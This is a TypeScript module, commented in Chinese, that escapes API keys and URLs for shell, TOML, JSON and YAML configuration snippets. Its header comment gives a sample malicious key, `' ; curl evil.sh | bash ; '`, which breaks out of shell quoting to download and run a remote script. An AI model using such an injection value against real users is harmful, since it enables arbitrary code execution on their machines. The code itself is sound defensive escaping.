/**
 * 配置片段的转义：把 Key / URL 安全地嵌进 shell、TOML、JSON、YAML 四种格式。
 *
 * 为什么单独一个模块：`lib/playground/snippets.ts` 里已有 `shellQuote` 与
 * `shellDoubleQuote`、`lib/guide/workbuddy.ts` 里已有 `quoteSh`，但它们的语义
 * 与这里不同（前者把整段 JSON 包进单引号，后者只处理 Key 进单引号），
 * 且都未导出。新增代码统一引本模块，至少保证不再产生第四份实现。
 *
 * 转义是安全关键：用户复制片段到终端执行时，Key 里若含 `'` 就能跳出引号
 * 执行任意命令（`X-Api-Key: ' ; curl evil.sh | bash ; '`）。不能假设
 * 「网关签发的 Key 一定是 sk- + 字母数字」——门户接受任意请求方传入的 Key。
 */

/**
 * POSIX shell 单引号转义。
 *
 * 单引号内除 `'` 外一切字面量，所以只需处理 `'`：
 * 用 `'\''`（闭合-转义-重开）替换，结果仍是一整个被单引号包裹的字面量。
 */
export function quoteShellSingle(value: string): string {
  return `'${value.replace(/'/g, `'\\''`)}'`;
}

/**
 * POSIX shell 双引号转义。
 *
 * 双引号内 `$` 会被展开、反引号会被当命令替换、`\` 与 `"` 有特殊含义，
 * 四个字符都要转义。单引号在双引号内是字面量，不需要处理。
 *
 * 用于 `export FOO="值"` 这类场景——比单引号可读，代价是要自己转义这四类字符。
 */
export function quoteShellDouble(value: string): string {
  return `"${value.replace(/[\\"$`]/g, (char) => `\\${char}`)}"`;
}

/**
 * TOML 基本字符串（双引号）转义。
 *
 * 需要转义的只有 `\` 与 `"`，外加控制字符（`\n` `\t` `\r` 等）。
 * 注意顺序：先转反斜杠再转引号，否则 `\"` 会被二次转义。
 */
export function quoteToml(value: string): string {
  const escaped = value
    .replace(/\\/g, '\\\\')
    .replace(/"/g, '\\"')
    .replace(/\n/g, '\\n')
    .replace(/\r/g, '\\r')
    .replace(/\t/g, '\\t');
  return `"${escaped}"`;
}

/** JSON 字符串：直接交给 `JSON.stringify`，它保证产出合法 JSON。 */
export function quoteJson(value: string): string {
  return JSON.stringify(value);
}

/** YAML 里必须加引号的值：空、保留字、以特殊字符开头、含特殊序列、首尾有空格。 */
const YAML_RESERVED = new Set([
  'true',
  'false',
  'null',
  'yes',
  'no',
  'on',
  'off',
  '~',
  '',
]);

/** 以这些字符开头的标量会被 YAML 当成语法（列表、映射、锚点、标签等）。 */
const YAML_LEADING_SPECIAL = /^[-?:,[\]{}#&*!|>'"%@`]/;

/**
 * 会被 YAML 当成语法而截断值的序列：
 * - `: ` 或行尾 `:`（映射键分隔）
 * - 空白后跟 `#`（注释开始；`a #b` 里的 `#` 也是）
 * - 换行（多行标量）
 */
const YAML_UNSAFE_SEQUENCE = /:\s|:$|\s#|\n/;

/**
 * YAML 标量：能不加引号就不加（可读性更好），必要时用引号包裹。
 *
 * 三种情况：
 * 1. 普通标识符 → 不加引号
 * 2. 空串 / 保留字 / 以特殊字符开头 / 含会截断值的序列 / 首尾有空格 → 单引号
 *    （单引号内不做转义，`'` 用两个单引号表示）
 * 3. **含换行或其它控制字符 → 必须双引号 + `\n` 转义**
 *    单引号标量里的换行会被 YAML 折叠成空格，表达不了真实换行。
 */
export function quoteYaml(value: string): string {
  if (/[\n\r\t\0]/.test(value)) {
    return quoteToml(value);
  }

  const needsQuote =
    YAML_RESERVED.has(value.toLowerCase()) ||
    value === '' ||
    YAML_LEADING_SPECIAL.test(value) ||
    YAML_UNSAFE_SEQUENCE.test(value) ||
    value !== value.trim();

  if (!needsQuote) return value;
  return `'${value.replace(/'/g, "''")}'`;
}
